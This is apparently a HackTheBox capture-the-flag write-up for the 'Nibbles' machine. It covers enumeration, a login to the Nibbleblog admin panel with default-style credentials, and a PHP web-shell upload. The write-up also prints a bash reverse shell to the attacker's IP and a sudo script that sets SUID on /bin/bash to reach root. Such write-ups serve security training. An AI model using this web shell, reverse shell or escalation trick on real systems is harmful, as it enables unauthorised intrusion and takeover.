---
title: "Nibbles HackTheBox Writeup: Nibbleblog Upload RCE and Sudo Abuse"
description: >-
  Nibbles HackTheBox Easy Linux machine writeup covering Abusing Nibbleblog -
  Remote Code Execution via File Upload, Abusing Sudoers Privilege (Privilege
  Escalation), with practical enumeration, exploit
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - nibbles
  - abusing-sudoers-privilege-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Nibbles

{% embed url="https://app.hackthebox.com/machines/121" %}

{% hint style="warning" %}
**Skills:**

* Abusing Nibbleblog - Remote Code Execution via File Upload
* Abusing Sudoers Privilege (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2559).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2560).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.10.75 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2561).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (22.80)

<figure><img src="../../../.gitbook/assets/image (2562).png" alt="" width="563"><figcaption></figcaption></figure>

Port version scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.10.75 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2563).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (2564).png" alt=""><figcaption></figcaption></figure>

By inspecting the source code of the web page, we notice the presence of a `/nibbleblog` directory.

<figure><img src="../../../.gitbook/assets/image (2565).png" alt=""><figcaption></figcaption></figure>

### Nibbles Blog - CMS

<figure><img src="../../../.gitbook/assets/image (2566).png" alt=""><figcaption></figcaption></figure>

The site appears to be a CMS called Nibbleblog. We'll use `gobuster` to search for additional directories:

```bash
gobuster dir -u http://10.10.10.75/nibbleblog/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

<figure><img src="../../../.gitbook/assets/image (2568).png" alt=""><figcaption></figcaption></figure>

#### PHP File Search:

When searching for PHP files we find a `admin.php` file which appears to correspond to an admin panel.

<figure><img src="../../../.gitbook/assets/image (2569).png" alt=""><figcaption></figcaption></figure>

#### Attempting to Login with Credentials:

We are trying to connect with the following credentials:

* **User**: admin
* **Password**: nibbles

<figure><img src="../../../.gitbook/assets/image (2570).png" alt=""><figcaption></figcaption></figure>

It works and we access the administration interface.

<figure><img src="../../../.gitbook/assets/image (2571).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Nibbleblog - File Upload

We discover a functionality allowing you to download images:

<figure><img src="../../../.gitbook/assets/image (2572).png" alt=""><figcaption></figcaption></figure>

We will create a `cmd.php` file with the following code to allow command execution

```bash
<?php
echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>";
?>
```

The file will be downloaded to the `content` directory, where we find a `private` subfolder containing plugins.

<figure><img src="../../../.gitbook/assets/{F479214E-BF39-4E2F-9C58-080BA47992C4}.png" alt=""><figcaption></figcaption></figure>

#### Executing Commands via File Upload:

Thanks to the `cmd` parameter we can execute commands. For example, we use the following URL to get system ID information:

<pre class="language-bash"><code class="lang-bash"><strong>/image.php?cmd=id
</strong></code></pre>

<figure><img src="../../../.gitbook/assets/{5D5A12A0-9B61-4593-B3A1-6DECFA728518}.png" alt=""><figcaption></figcaption></figure>

We gain access to the server via a reverse shell. We listen to our machine on port 443:

```bash
nc -nlvp 443
```

Then, we run the reverse shell on the target machine:

```bash
bash -c "bash -i >%26 /dev/tcp/10.10.14.7/443 0>%261"
```

<figure><img src="../../../.gitbook/assets/image (2573).png" alt=""><figcaption></figcaption></figure>

#### Terminal Stabilization :

In the terminal, we perform the following steps to stabilize the session:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (2574).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation :

### Sudo - monitor.sh (no such file)

We discover a vulnerability related to running scripts with sudo privileges.

<figure><img src="../../../.gitbook/assets/image (2575).png" alt=""><figcaption></figcaption></figure>

The `monitor.sh` file appears to be nowhere to be found, but we can create a script that will run as root. We start by creating the necessary directories:

```bash
cd /home/nibbler
mkdir personal
cd !$
mkdir stuff
cd !$
```

We place the `monitor.sh` file there with the following content:

```bash
chmod u+s /bin/bash
```

We then run the script with sudo privileges:

```bash
sudo /home/nibbler/personal/stuff/monitor.sh
```

This allows you to modify the permissions of `/bin/bash` by adding the SUID bit. We then execute the following command to obtain a shell with root privileges:

```bash
bash -p
```

<figure><img src="../../../.gitbook/assets/image (2576).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2577).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{B96AEFD6-475C-4153-BFE4-3B63EE34C503}.png" alt="" width="525"><figcaption></figcaption></figure>
